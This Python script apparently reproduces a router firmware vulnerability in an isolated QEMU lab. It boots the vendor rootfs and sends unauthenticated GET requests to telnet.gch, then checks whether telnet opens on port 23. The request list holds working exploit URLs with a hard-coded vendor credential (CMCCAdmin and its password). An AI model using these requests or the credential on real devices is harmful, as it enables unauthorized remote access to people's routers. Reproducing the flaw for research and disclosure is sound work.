"""Boot the vendor rootfs once in QEMU (virt machine, Debian armmp kernel, initramfs rebuilt from the
UBIFS rootfs of the firmware sample) and send the telnet.gch PoC requests with curl through hostfwd
while the guest observer is between its "=== PROBE poc ===" and "=== ENDNET poc ===" markers.
No request carries a cookie or any other credential: every probe is an unauthenticated GET."""
import socket, subprocess as sp, os, sys, shlex, signal, re, time, json, datetime
from pathlib import Path
W, O, K = (Path(os.environ[s]) for s in ('W', 'OUT', 'KDIR'))
label = sys.argv[1] if len(sys.argv) > 1 else 'poc'
d = O / 'evidence' / label; d.mkdir(parents=True, exist_ok=True)
log = d / 'console.log'
ENC = 'aDm8H%25MdA'   # URL-encoded form of aDm8H%MdA
RAW = 'aDm8H%MdA'     # literal percent
PROBES = {
 'poc': [('00_root', '/'), ('01_telnet_enc', '/telnet.gch?usr=CMCCAdmin&psw=%s&cmd=1' % ENC),
         ('02_telnet_wrong', '/telnet.gch?usr=CMCCAdmin&psw=WrongPass123&cmd=1'),
         ('03_path_enc', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % ENC),
         ('04_path_raw', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % RAW),
         ('05_path_wrong', '/usr=CMCCAdmin&psw=WrongPass123&cmd=1&telnet.gch'),
         ('06_getpage', '/getpage.gch?pid=1002&nextpage=telnet.gch&usr=CMCCAdmin&psw=%s&cmd=1' % ENC),
         ('07_unknown', '/nonexistent.gch'), ('08_pid701', '/getpage.gch?pid=701'), ('09_pid700', '/getpage.gch?pid=700'),
         ('10_index', '/index.gch?usr=CMCCAdmin&psw=%s&cmd=1' % ENC), ('11_root_after', '/')],
 # A/B: telnetd is started BEFORE any request; stage ab1 = wrong password, stage ab2 = hard-coded password
 'ab':  [],
 'ab1': [('c0_root', '/'), ('c1_telnet_enc', '/telnet.gch?usr=CMCCAdmin&psw=%s&cmd=1' % ENC),
         ('c2_path_wrong', '/usr=CMCCAdmin&psw=WrongPass123&cmd=1&telnet.gch')],
 'ab2': [('p1_path_enc', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % ENC),
         ('p2_path_raw', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % RAW)],
 # ab4 readback: httpd only; telnetd is restarted before each STATE marker
 'e1': [('r0_root', '/'), ('r1_good_cmd1', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % ENC)],
 'e2': [('r2_wrong_cmd0', '/usr=CMCCAdmin&psw=WrongPass123&cmd=0&telnet.gch'),
        ('r3_wrong_cmd1', '/usr=CMCCAdmin&psw=WrongPass123&cmd=1&telnet.gch')],
 'e3': [('r4_good_cmd0', '/usr=CMCCAdmin&psw=%s&cmd=0&telnet.gch' % ENC)],
 'e4': [('r5_good_cmd1', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % ENC),
        ('r6_good_cmd1_raw', '/usr=CMCCAdmin&psw=%s&cmd=1&telnet.gch' % RAW)],
}
def now(): return datetime.datetime.now().astimezone().isoformat(timespec='seconds')
def stop(a, b): raise SystemExit(128 + a)
for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT): signal.signal(sig, stop)
def get_pids():
    p = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True)
    return [s for s in p.stdout.splitlines() if str(W) + '/' in s]
assert not get_pids(), 'another VM for this sample is active'
with socket.socket() as s:
    s.bind(('127.0.0.1', 0)); port = s.getsockname()[1]
with socket.socket() as s:
    s.bind(('127.0.0.1', 0)); port23 = s.getsockname()[1]
args = ['/usr/bin/qemu-system-arm', '-M', 'virt,highmem=off', '-accel', 'tcg', '-cpu', 'cortex-a15',
        '-m', '512M', '-smp', '2', '-display', 'none', '-monitor', 'none', '-serial', 'stdio', '-no-reboot',
        '-kernel', str(K / 'vmlinuz-6.1.0-50-armmp'), '-initrd', str(W / 'root.cpio.gz'),
        '-append', 'console=ttyAMA0,115200 rdinit=/lab/early panic=-1 loglevel=7 labmode=' + label,
        '-netdev', 'user,id=n0,restrict=on,net=10.0.2.0/24,dhcpstart=10.0.2.15,hostfwd=tcp:127.0.0.1:%s-192.168.101.1:80,hostfwd=tcp:127.0.0.1:%s-192.168.101.1:23' % (port, port23),
        '-device', 'virtio-net-device,netdev=n0']
(d / 'qemu.txt').write_text(shlex.join(args) + '\n')
probes = {}
t = time.monotonic()
info = {'start': now(), 'mode': label, 'port': port, 'port23': port23, 'probes': probes, 'cookie_sent': False}
def grab():
    s = socket.socket(); s.settimeout(5)
    try:
        s.connect(('127.0.0.1', port23)); s.settimeout(3)
        try: data = s.recv(256)
        except socket.timeout: data = b''
        return 'connected', repr(data)
    except Exception as e:
        return 'connect failed', '%s: %s' % (type(e).__name__, e)
    finally: s.close()

def save(): (d / 'run.json').write_text(json.dumps(info, indent=2) + '\n')
with log.open('wb') as console, (d / 'qemu.stderr').open('wb') as err, (d / 'probes.txt').open('wb') as tr:
    vm = sp.Popen(args, stdin=sp.DEVNULL, stdout=console, stderr=err)
    try:
        info['pid'] = vm.pid; save()
        print(now(), label, vm.pid, port, flush=True)
        while vm.poll() is None and time.monotonic() - t < 200:
            data = log.read_bytes()
            if len(data) > 24 * 1024 * 1024: info['limit'] = 'serial log size'; break
            for kind, stage in re.findall(rb'=== (PROBE|STATE) ([A-Za-z0-9]+)(?::.*?)? ===', data):
                name = ('S:' if kind == b'STATE' else '') + stage.decode()
                if name in probes: continue
                probes[name] = {}
                if kind == b'STATE':
                    res, detail = grab()
                    probes[name] = {'tcp23_via_hostfwd': res, 'detail': detail, 'time': now()}
                    (d / ('%s_port23.txt' % name)).write_text('%s %s %s\n' % (now(), res, detail))
                    tr.write(('\n=== %s TCP/23 banner grab %s ===\n%s %s\n' % (name, now(), res, detail)).encode()); tr.flush()
                    print(name, res, detail, flush=True); save(); continue
                for tag, path in PROBES.get(name, []):
                    url = 'http://127.0.0.1:%d%s' % (port, path)
                    cmd = ['curl', '-q', '--globoff', '--path-as-is', '--noproxy', '*', '-sv', '--raw', '-i',
                           '--connect-timeout', '2', '--max-time', '8', '-H', 'Host: 192.168.101.1',
                           '-H', 'Connection: close', url]
                    try:
                        r = sp.run(cmd, capture_output=True, timeout=12)
                        out, er, rc = r.stdout, r.stderr, r.returncode
                    except sp.TimeoutExpired as e:
                        out, er, rc = e.stdout or b'', e.stderr or b'', 'timeout'
                    (d / ('%s.raw' % tag)).write_bytes(out)
                    (d / ('%s.log' % tag)).write_bytes(er)
                    tr.write(('\n=== %s %s %s ===\n%s\n' % (name, tag, now(), shlex.join(cmd))).encode() + er + out +
                             ('\n[curl exit=%s stdout=%d bytes]\n' % (rc, len(out))).encode()); tr.flush()
                    m = re.match(rb'HTTP/1\.[01] (\d+)', out)
                    probes[name][tag] = {'method': 'GET', 'path': path, 'curl_exit': rc, 'status': m.group(1).decode() if m else None,
                                         'response_bytes': len(out)}
                    print(name, tag, probes[name][tag]['status'], rc, len(out), flush=True)
                save()
            if b'=== B13 DONE ===' in data:
                info['observations_complete'] = True; break
            time.sleep(.25)
    finally:
        if vm.poll() is None:
            vm.terminate()
            try: vm.wait(6)
            except sp.TimeoutExpired:
                vm.kill(); vm.wait()
        info.update(end=now(), elapsed=round(time.monotonic() - t, 2), qemu_rc=vm.returncode, remaining=get_pids())
        save()
        print(now(), 'elapsed', info['elapsed'], 'qemu_rc', vm.returncode, 'remaining', info['remaining'], flush=True)
